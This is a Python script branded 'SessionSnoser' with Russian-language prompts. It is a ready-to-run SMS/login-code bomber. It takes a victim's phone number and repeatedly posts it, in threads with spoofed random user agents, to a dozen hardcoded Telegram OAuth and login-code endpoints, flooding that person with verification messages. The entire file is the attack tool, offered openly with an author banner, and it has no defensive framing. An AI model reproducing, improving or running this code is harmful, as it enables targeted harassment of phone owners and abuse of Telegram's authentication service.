import requests
import fake_useragent
import pyfiglet
from termcolor import colored
import threading
import colorama

colorama.init()

ascii_banner = pyfiglet.figlet_format("SessionSnoser")
colored_banner = colored(ascii_banner, color='magenta')  
print(colored_banner)
print("By idk|alexstrazafire")

def send_request_to_url(url, phone_number, headers):
    try:
        data = {'phone': phone_number}
        requests.post(url, headers=headers, data=data)
        print(colored(f"успешно отправлено на: {url}", 'green'))
    except Exception as e:
        print(colored(f"ошибка при отправке на {url}: {e}", 'red'))

def send_requests(phone_number, repeat_count):
    urls = [
        'https://oauth.telegram.org/auth/request?bot_id=1852523856&origin=https%3A%2F%2Fcabinet.presscode.app&embed=1&return_to=https%3A%2F%2Fcabinet.presscode.app%2Flogin',
        'https://translations.telegram.org/auth/request',
        'https://oauth.telegram.org/auth?bot_id=5444323279&origin=https%3A%2F%2Ffragment.com&request_access=write&return_to=https%3A%2F%2Ffragment.com%2F',
        'https://oauth.telegram.org/auth/request?bot_id=1199558236&origin=https%3A%2F%2Fbot-t.com&embed=1&request_access=write&return_to=https%3A%2F%2Fbot-t.com%2Flogin',
        'https://oauth.telegram.org/auth/request?bot_id=1093384146&origin=https%3A%2F%2Foff-bot.ru&embed=1&request_access=write&return_to=https%3A%2F%2Foff-bot.ru%2Fregister%2Fconnected-accounts%2Fsmodders_telegram%2F%3Fsetup%3D1',
        'https://oauth.telegram.org/auth/request?bot_id=466141824&origin=https%3A%2F%2Fmipped.com&embed=1&request_access=write&return_to=https%3A%2F%2Fmipped.com%2Ff%2Fregister%2Fconnected-accounts%2Fsmodders_telegram%2F%3Fsetup%3D1',
        'https://oauth.telegram.org/auth/request?bot_id=5463728243&origin=https%3A%2F%2Fwww.spot.uz&return_to=https%3A%2F%2Fwww.spot.uz%2Fru%2F2022%2F04%2F29%2Fyoto%2F%23',
        'https://oauth.telegram.org/auth/request?bot_id=1733143901&origin=https%3A%2F%2Ftbiz.pro&embed=1&request_access=write&return_to=https%3A%2F%2Ftbiz.pro%2Flogin',
        'https://oauth.telegram.org/auth/request?bot_id=319709511&origin=https%3A%2F%2Ftelegrambot.biz&embed=1&return_to=https%3A%2F%2Ftelegrambot.biz%2F',
        'https://oauth.telegram.org/auth/request?bot_id=1199558236&origin=https%3A%2F%2Fbot-t.com&embed=1&return_to=https%3A%%2Fbot-t.com%2Flogin',
        'https://oauth.telegram.org/auth/request?bot_id=1803424014&origin=https%3A%2F%2Fru.telegram-store.com&embed=1&request_access=write&return_to=https%3A%2F%2Fru.telegram-store.com%2Fcatalog%2Fsearch',
        'https://oauth.telegram.org/auth/request?bot_id=210944655&origin=https%3A%2F%2Fcombot.org&embed=1&request_access=write&return_to=https%3A%2F%2Fcombot.org%2Flogin',
        'https://my.telegram.org/auth/send_password'
    ]

    for i in range(repeat_count):
        print(colored(f"начинается цикл {i + 1}/{repeat_count}", 'yellow'))
        threads = []
        user_agent = fake_useragent.UserAgent().random
        headers = {'user-agent': user_agent}
        for url in urls:
            thread = threading.Thread(target=send_request_to_url, args=(url, phone_number, headers))
            threads.append(thread)
            thread.start()
        
        for thread in threads:
            thread.join()
        print(colored(f"цикл {i + 1} завершен.", 'yellow'))


if __name__ == "__main__":
    phone_number = input("введите номер телефона: ")
    repeat_count_str = input("введите количество повторений (по умолчанию 3): ")
    try:
        repeat_count = int(repeat_count_str)
    except ValueError:
        repeat_count = 3
    send_requests(phone_number, repeat_count)